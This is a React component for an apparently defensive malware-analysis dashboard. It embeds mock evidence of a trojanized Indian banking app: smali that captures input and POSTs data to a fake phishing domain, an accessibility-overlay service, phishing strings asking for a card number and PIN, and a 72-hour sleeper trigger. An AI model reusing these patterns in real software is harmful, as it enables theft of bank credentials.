import React, { useState } from 'react';
import { ShieldAlert, BookOpen, ChevronRight, AlertOctagon, HelpCircle, Check, CornerDownRight, FileText } from 'lucide-react';

export default function ThreatDossier({ result }) {
  const [activeTab, setActiveTab] = useState('g1');

  if (!result) return null;

  const getScoreColor = (score) => {
    if (score >= 80) return 'var(--color-pink)';
    if (score >= 50) return 'var(--color-amber)';
    if (score >= 20) return 'var(--color-purple)';
    return 'var(--color-green)';
  };

  const getRiskBandClass = (band) => {
    if (band === 'CRITICAL THREAT') return 'cyber-badge critical';
    if (band === 'HIGH THREAT') return 'cyber-badge critical';
    if (band === 'MEDIUM THREAT') return 'cyber-badge high';
    return 'cyber-badge low';
  };

  // Generate Radar Chart SVG Points
  // SVG size is 300x300, center at 150,150, max radius 90.
  const getRadarPoints = (dataKey) => {
    const center = 150;
    const maxRadius = 90;
    const angles = [0, 60, 120, 180, 240, 300];
    
    return angles.map((angle, i) => {
      const rad = (angle - 90) * (Math.PI / 180);
      // Map score percentage to radius
      let percentage = 0;
      const strand = result.radarChart[i];
      if (dataKey === 'ssa') percentage = strand.ssa;
      else if (dataKey === 'ml') percentage = strand.mlClassifier;
      else if (dataKey === 'av') percentage = strand.traditionalAV;

      const radius = (percentage / 100) * maxRadius;
      const x = center + radius * Math.cos(rad);
      const y = center + radius * Math.sin(rad);
      return `${x},${y}`;
    }).join(' ');
  };

  const getAxisPoints = () => {
    const center = 150;
    const maxRadius = 100;
    const angles = [0, 60, 120, 180, 240, 300];
    return angles.map((angle) => {
      const rad = (angle - 90) * (Math.PI / 180);
      const x = center + maxRadius * Math.cos(rad);
      const y = center + maxRadius * Math.sin(rad);
      return { x, y };
    });
  };

  const axisPoints = getAxisPoints();
  const strandLabels = ["G1 Semantic", "G2 Permission", "G3 Phish", "G4 Network", "G5 Temporal", "G6 Lineage"];

  return (
    <div style={{ display: 'flex', flexDirection: 'column', gap: '24px' }}>
      
      {/* 1. Score Widget & Radar Chart */}
      <div style={{ display: 'grid', gridTemplateColumns: 'repeat(auto-fit, minmax(320px, 1fr))', gap: '24px' }}>
        
        {/* Gauge Widget */}
        <div className="glass-panel" style={{ padding: '24px', display: 'flex', flexDirection: 'column', alignItems: 'center', justifyContent: 'center', position: 'relative' }}>
          <h3 style={{ fontFamily: 'var(--font-cyber)', fontSize: '0.9rem', color: 'var(--text-secondary)', alignSelf: 'flex-start', borderBottom: '1px solid var(--border-glow)', width: '100%', paddingBottom: '8px', marginBottom: '20px' }}>
            COMPOSITE PHANTOM SCORE
          </h3>

          <div style={{ position: 'relative', width: '200px', height: '200px', display: 'flex', alignItems: 'center', justifyContent: 'center' }}>
            <svg width="200" height="200" viewBox="0 0 100 100">
              {/* Background circle */}
              <circle cx="50" cy="50" r="42" fill="transparent" stroke="var(--bg-tertiary)" strokeWidth="6" />
              {/* Score circle */}
              <circle 
                cx="50" 
                cy="50" 
                r="42" 
                fill="transparent" 
                stroke={getScoreColor(result.phantomScore)} 
                strokeWidth="6" 
                strokeDasharray="263.8"
                strokeDashoffset={263.8 - (263.8 * result.phantomScore) / 100}
                strokeLinecap="round"
                style={{
                  transition: 'stroke-dashoffset 1.5s ease-out-in',
                  transform: 'rotate(-90deg)',
                  transformOrigin: '50% 50%'
                }}
              />
            </svg>
            <div style={{ position: 'absolute', display: 'flex', flexDirection: 'column', alignItems: 'center', justifyContent: 'center' }}>
              <span style={{ fontFamily: 'var(--font-cyber)', fontSize: '2.5rem', fontWeight: '900', color: getScoreColor(result.phantomScore) }}>
                {result.phantomScore}
              </span>
              <span style={{ fontSize: '0.7rem', color: 'var(--text-secondary)', textTransform: 'uppercase', letterSpacing: '1px' }}>
                / 100 pts
              </span>
            </div>
          </div>
          
          <div style={{ textAlign: 'center', marginTop: '16px' }}>
            <span className={getRiskBandClass(result.riskBand)} style={{ fontSize: '0.9rem', padding: '6px 12px' }}>
              {result.riskBand}
            </span>
            <div style={{ fontSize: '0.75rem', color: 'var(--text-secondary)', marginTop: '8px', fontFamily: 'var(--font-mono)' }}>
              MD5: {result.md5}
            </div>
          </div>
        </div>

        {/* Radar Chart SVG Widget */}
        <div className="glass-panel" style={{ padding: '24px', display: 'flex', flexDirection: 'column', alignItems: 'center' }}>
          <h3 style={{ fontFamily: 'var(--font-cyber)', fontSize: '0.9rem', color: 'var(--text-secondary)', alignSelf: 'flex-start', borderBottom: '1px solid var(--border-glow)', width: '100%', paddingBottom: '8px', marginBottom: '10px' }}>
            DETECTION COVERAGE BY GENOME STRAND
          </h3>

          <div style={{ width: '300px', height: '220px', display: 'flex', justifyContent: 'center', alignItems: 'center' }}>
            <svg width="300" height="230" style={{ overflow: 'visible' }}>
              {/* Outer boundary concentric hexagon grid */}
              {[0.2, 0.4, 0.6, 0.8, 1.0].map((scale, gridIdx) => {
                const r = scale * 90;
                const points = [0, 60, 120, 180, 240, 300].map((angle) => {
                  const rad = (angle - 90) * (Math.PI / 180);
                  const x = 150 + r * Math.cos(rad);
                  const y = 115 + r * Math.sin(rad);
                  return `${x},${y}`;
                }).join(' ');
                
                return (
                  <polygon 
                    key={gridIdx} 
                    points={points} 
                    fill="none" 
                    stroke="rgba(255,255,255,0.06)" 
                    strokeWidth="1" 
                  />
                );
              })}

              {/* Axis lines */}
              {axisPoints.map((pt, i) => (
                <line 
                  key={i} 
                  x1="150" 
                  y1="115" 
                  x2={pt.x} 
                  y2={pt.y + 15} 
                  stroke="rgba(255,255,255,0.1)" 
                  strokeWidth="1" 
                />
              ))}

              {/* Axis labels */}
              {axisPoints.map((pt, i) => {
                const labelRad = ((i * 60) - 90) * (Math.PI / 180);
                // Offset labels outside the radar slightly
                const offsetMultiplier = 110;
                const lx = 150 + offsetMultiplier * Math.cos(labelRad);
                const ly = 115 + offsetMultiplier * Math.sin(labelRad);
                
                let textAnchor = 'middle';
                if (Math.cos(labelRad) > 0.1) textAnchor = 'start';
                if (Math.cos(labelRad) < -0.1) textAnchor = 'end';

                return (
                  <text 
                    key={i} 
                    x={lx} 
                    y={ly + 4} 
                    fill="var(--text-secondary)" 
                    fontSize="9" 
                    fontFamily="var(--font-cyber)"
                    textAnchor={textAnchor}
                  >
                    {strandLabels[i]}
                  </text>
                );
              })}

              {/* Polygons */}
              {/* Traditional AV */}
              <polygon 
                points={getRadarPoints('av').replace(/,(\d+)/g, (match, p1) => `,${parseFloat(p1) - 35}`)} // shift center to y=115
                fill="rgba(255, 0, 85, 0.05)" 
                stroke="var(--color-pink)" 
                strokeWidth="1" 
                strokeDasharray="2, 2"
              />
              {/* ML Classifier */}
              <polygon 
                points={getRadarPoints('ml').replace(/,(\d+)/g, (match, p1) => `,${parseFloat(p1) - 35}`)} 
                fill="rgba(255, 170, 0, 0.05)" 
                stroke="var(--color-amber)" 
                strokeWidth="1" 
              />
              {/* SecureStrand AI (Ours) */}
              <polygon 
                points={getRadarPoints('ssa').replace(/,(\d+)/g, (match, p1) => `,${parseFloat(p1) - 35}`)} 
                fill="rgba(0, 240, 255, 0.15)" 
                stroke="var(--color-cyan)" 
                strokeWidth="2" 
              />
            </svg>
          </div>
          
          <div style={{ display: 'flex', gap: '16px', fontSize: '0.75rem', marginTop: '10px' }}>
            <span style={{ display: 'flex', alignItems: 'center', gap: '4px' }}>
              <span style={{ width: '10px', height: '2px', background: 'var(--color-cyan)', display: 'inline-block' }}></span> SecureStrand AI
            </span>
            <span style={{ display: 'flex', alignItems: 'center', gap: '4px' }}>
              <span style={{ width: '10px', height: '2px', background: 'var(--color-amber)', display: 'inline-block' }}></span> ML Classifier
            </span>
            <span style={{ display: 'flex', alignItems: 'center', gap: '4px' }}>
              <span style={{ width: '10px', height: '2px', background: 'var(--color-pink)', borderStyle: 'dashed', display: 'inline-block' }}></span> Traditional AV
            </span>
          </div>
        </div>

      </div>

      {/* 2. Interactive Strand Breakdown */}
      <div className="glass-panel" style={{ padding: '24px' }}>
        <h3 style={{ fontFamily: 'var(--font-cyber)', fontSize: '0.9rem', color: 'var(--text-secondary)', borderBottom: '1px solid var(--border-glow)', paddingBottom: '12px', marginBottom: '16px' }}>
          MULTI-DIMENSIONAL DNA BEHAVIORAL STRANDS
        </h3>

        <div style={{ display: 'grid', gridTemplateColumns: '1fr 3fr', gap: '20px' }}>
          
          {/* Vertical Strand Navigation Tabs */}
          <div style={{ display: 'flex', flexDirection: 'column', gap: '8px' }}>
            {Object.keys(result.phantomBreakdown).map((key) => {
              const active = activeTab === key;
              const bData = result.phantomBreakdown[key];
              
              return (
                <button
                  key={key}
                  onClick={() => setActiveTab(key)}
                  className={`cyber-btn ${active ? 'active' : ''}`}
                  style={{
                    textAlign: 'left',
                    padding: '12px 14px',
                    fontSize: '0.75rem',
                    textTransform: 'uppercase',
                    display: 'flex',
                    flexDirection: 'column',
                    alignItems: 'flex-start',
                    gap: '4px',
                    width: '100%',
                    clipPath: 'none',
                    borderColor: active ? 'var(--color-cyan)' : 'rgba(255, 255, 255, 0.05)',
                    background: active ? 'rgba(0, 240, 255, 0.08)' : 'var(--bg-tertiary)'
                  }}
                >
                  <span style={{ fontWeight: 'bold' }}>{bData.name.split(' - ')[0]}</span>
                  <span style={{ fontSize: '0.65rem', color: active ? 'var(--color-cyan)' : 'var(--text-secondary)' }}>
                    Contribution: {bData.score} pts
                  </span>
                </button>
              );
            })}
          </div>

          {/* Detailed Selected Strand Content */}
          <div style={{ background: 'var(--bg-secondary)', border: '1px solid rgba(255,255,255,0.05)', borderRadius: '8px', padding: '20px', minHeight: '260px', display: 'flex', flexDirection: 'column', justifyContent: 'space-between' }}>
            <div>
              <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', borderBottom: '1px solid rgba(255,255,255,0.05)', paddingBottom: '10px', marginBottom: '14px' }}>
                <h4 style={{ fontFamily: 'var(--font-cyber)', color: 'var(--color-cyan)', fontSize: '0.95rem' }}>
                  {result.phantomBreakdown[activeTab].name}
                </h4>
                <div style={{ display: 'flex', gap: '10px' }}>
                  <span className="cyber-badge low" style={{ background: 'rgba(255,255,255,0.05)', border: 'none', color: 'var(--text-secondary)' }}>
                    Base Weight: {result.phantomBreakdown[activeTab].base} pts
                  </span>
                  <span className="cyber-badge high" style={{ color: 'var(--color-amber)', borderColor: 'rgba(255,170,0,0.2)' }}>
                    Banking Boost: +{result.phantomBreakdown[activeTab].boost} pts
                  </span>
                </div>
              </div>

              <div style={{ display: 'flex', flexDirection: 'column', gap: '12px' }}>
                <p style={{ fontSize: '0.85rem', lineHeight: '1.5', color: 'var(--text-primary)' }}>
                  <strong>AI Analysis Summary:</strong> {result.phantomBreakdown[activeTab].detail}
                </p>

                {/* Simulated threat indicator */}
                <div style={{ display: 'flex', alignItems: 'center', gap: '8px', background: 'rgba(255,0,85,0.05)', padding: '10px', borderRadius: '6px', border: '1px solid rgba(255,0,85,0.1)' }}>
                  <AlertOctagon size={16} style={{ color: 'var(--color-pink)', flexShrink: 0 }} />
                  <span style={{ fontSize: '0.75rem', color: 'var(--color-pink)', fontFamily: 'var(--font-mono)' }}>
                    THREAT SIGNAL KEY: {getThreatSignalText(activeTab, result.id)}
                  </span>
                </div>
              </div>
            </div>

            {/* Code / Visual Evidence Mock */}
            <div style={{ marginTop: '20px' }}>
              <div style={{ fontSize: '0.7rem', color: 'var(--text-secondary)', textTransform: 'uppercase', marginBottom: '6px', fontFamily: 'var(--font-cyber)' }}>
                Evidence Repository (Normalized Smali AST Extract)
              </div>
              <pre style={{
                background: 'var(--bg-primary)',
                border: '1px solid rgba(255,255,255,0.03)',
                padding: '12px',
                borderRadius: '6px',
                fontFamily: 'var(--font-mono)',
                fontSize: '0.7rem',
                overflowX: 'auto',
                color: '#abb2bf',
                lineHeight: '1.4'
              }}>
                <code>{getStrandCodeMock(activeTab, result.packageName)}</code>
              </pre>
            </div>

          </div>

        </div>
      </div>

      {/* 3. Forensic Dossier & Recommended Actions */}
      <div className="glass-panel" style={{ padding: '24px', display: 'flex', flexDirection: 'column', gap: '20px' }}>
        <div style={{ borderBottom: '1px solid var(--border-glow)', paddingBottom: '12px', display: 'flex', alignItems: 'center', gap: '10px' }}>
          <FileText size={20} style={{ color: 'var(--color-cyan)' }} />
          <h3 style={{ fontFamily: 'var(--font-cyber)', fontSize: '1rem', color: 'var(--text-primary)' }}>
            NARRATOR AI (A-10) FORENSIC NARRATIVE DOSSIER
          </h3>
        </div>

        <div style={{
          background: 'rgba(0, 240, 255, 0.02)',
          borderLeft: '4px solid var(--color-cyan)',
          padding: '20px',
          borderRadius: '0 8px 8px 0',
        }}>
          <h4 style={{ fontFamily: 'var(--font-cyber)', color: 'var(--color-pink)', fontSize: '0.85rem', marginBottom: '8px' }}>
            {result.forensicDossier.title}
          </h4>
          <p style={{ fontSize: '0.85rem', lineHeight: '1.6', color: 'var(--text-primary)', textAlign: 'justify' }}>
            {result.forensicDossier.narrative}
          </p>
        </div>

        <div>
          <h4 style={{ fontFamily: 'var(--font-cyber)', fontSize: '0.85rem', color: 'var(--text-secondary)', marginBottom: '10px', display: 'flex', alignItems: 'center', gap: '6px' }}>
            <CornerDownRight size={14} style={{ color: 'var(--color-cyan)' }} />
            RECOMMENDED BANK-SECTOR MITIGATION ACTIONS:
          </h4>
          <div style={{ display: 'flex', flexDirection: 'column', gap: '8px' }}>
            {result.forensicDossier.actions.map((action, i) => (
              <div key={i} style={{ display: 'flex', alignItems: 'flex-start', gap: '8px', fontSize: '0.8rem' }}>
                <span style={{ background: 'rgba(0, 240, 255, 0.1)', color: 'var(--color-cyan)', width: '18px', height: '18px', display: 'flex', alignItems: 'center', justifySelf: 'center', justifyContent: 'center', borderRadius: '50%', fontSize: '0.7rem', fontWeight: 'bold', flexShrink: 0, marginTop: '2px' }}>
                  {i + 1}
                </span>
                <span style={{ color: 'var(--text-primary)' }}>{action}</span>
              </div>
            ))}
          </div>
        </div>
      </div>
      
    </div>
  );

  function getThreatSignalText(tab, id) {
    if (id === 'pdf-reader') return "NO THREAT CHARACTERISTICS IDENTIFIED";
    
    switch (tab) {
      case 'g1': return "Credential harvest patterns encoded in logic chains";
      case 'g2': return "High causality permission cluster (Overlay Abuse / Accessibility Bypass)";
      case 'g3': return "Urgency/authority phishing language & fraudulent branding assets";
      case 'g4': return "Command & Control dynamic server fingerprinting & telemetry channels";
      case 'g5': return "Environment evasion & delayed activation sleeper bombs";
      case 'g6': return "Repackaging provenance match to top financial templates";
      default: return "Dangerous execution signatures detected";
    }
  }

  function getStrandCodeMock(tab, pkg) {
    switch (tab) {
      case 'g1':
        return `.method public onBind(Landroid/content/Intent;)Landroid/os/IBinder;
    .locals 4
    const-string v0, "SbiPaymentWrapper"
    const-string v1, "Injected Payment Hook Initialized."
    invoke-static {v0, v1}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I
    # Hijacks text strings on focus change
    invoke-virtual {p0}, Lcom/sbi/quick/carepay/SbiPaymentWrapper;->captureInputData()V
    invoke-super {p0, p1}, Landroid/app/Service;->onBind(Landroid/content/Intent;)Landroid/os/IBinder;
    move-result-object v2
    return-object v2
.end method`;
      case 'g2':
        return `<service android:name=".services.OverlayBypassService"
          android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE"
          android:exported="true">
    <intent-filter>
        <action android:name="android.accessibilityservice.AccessibilityService" />
    </intent-filter>
    <meta-data android:name="android.accessibilityservice"
               android:resource="@xml/accessibility_service_config" />
</service>
<!-- Causal risk chain detected in manifest permission dependencies -->`;
      case 'g3':
        return `<string name="verify_title">STATE BANK OF INDIA - ACCOUNT SECURITY UPDATE</string>
<string name="verify_desc">Your account will be suspended within 2 hours. Please re-enter your 16-digit debit card number and PIN to verify your identity.</string>
<string name="input_prompt_card">Card Number</string>
<string name="input_prompt_pin">ATM PIN</string>
<!-- Alert: Phish sentiment matched with Urgency weight factor 9.4/10 -->`;
      case 'g4':
        return `const-string v0, "https://sbi-care-verify.xyz/api/v1/telemetry"
new-instance v1, Ljava/net/URL;
invoke-direct {v1, v0}, Ljava/net/URL;-><init>(Ljava/lang/String;)V
invoke-virtual {v1}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;
move-result-object v2
check-cast v2, Ljava/net/HttpURLConnection;
const-string v3, "POST"
invoke-virtual {v2, v3}, Ljava/net/HttpURLConnection;->setRequestMethod(Ljava/lang/String;)V
# Exfiltrates logs via dynamic JSON payload`;
      case 'g5':
        return `sget-wide v0, Lcom/sbi/quick/carepay/Trigger;->installTime:J
invoke-static {}, Ljava/lang/System;->currentTimeMillis()J
move-result-wide v2
sub-long/2org v2, v2, v0
# 72 hours in milliseconds = 259,200,000
const-wide v4, 0xf731400  # 259200000 ms
cmp-long v6, v2, v4
if-gez v6, :cond_0
# sleeper logic bypasses active sandbox
return-void
:cond_0
invoke-static {}, Lcom/sbi/quick/carepay/Trigger;->activatePayload()V`;
      case 'g6':
        return `Certificate:
    Owner: CN=Untrusted Dynamic Dev, OU=SecureStrand Scrapyard, O=Self-Signed
    Issuer: CN=Untrusted Dynamic Dev
    Valid from: Mon May 10 12:00:00 UTC 2026 until: Tue May 10 12:00:00 UTC 2027
Lineage Analysis:
    Base classes match com.sbi.quick version 4.12.0 (98.2% similarity index)
    Repackaging index: HIGH (trojanized patch detected)`;
      default:
        return `# No threat signature found. Code clean.`;
    }
  }
}
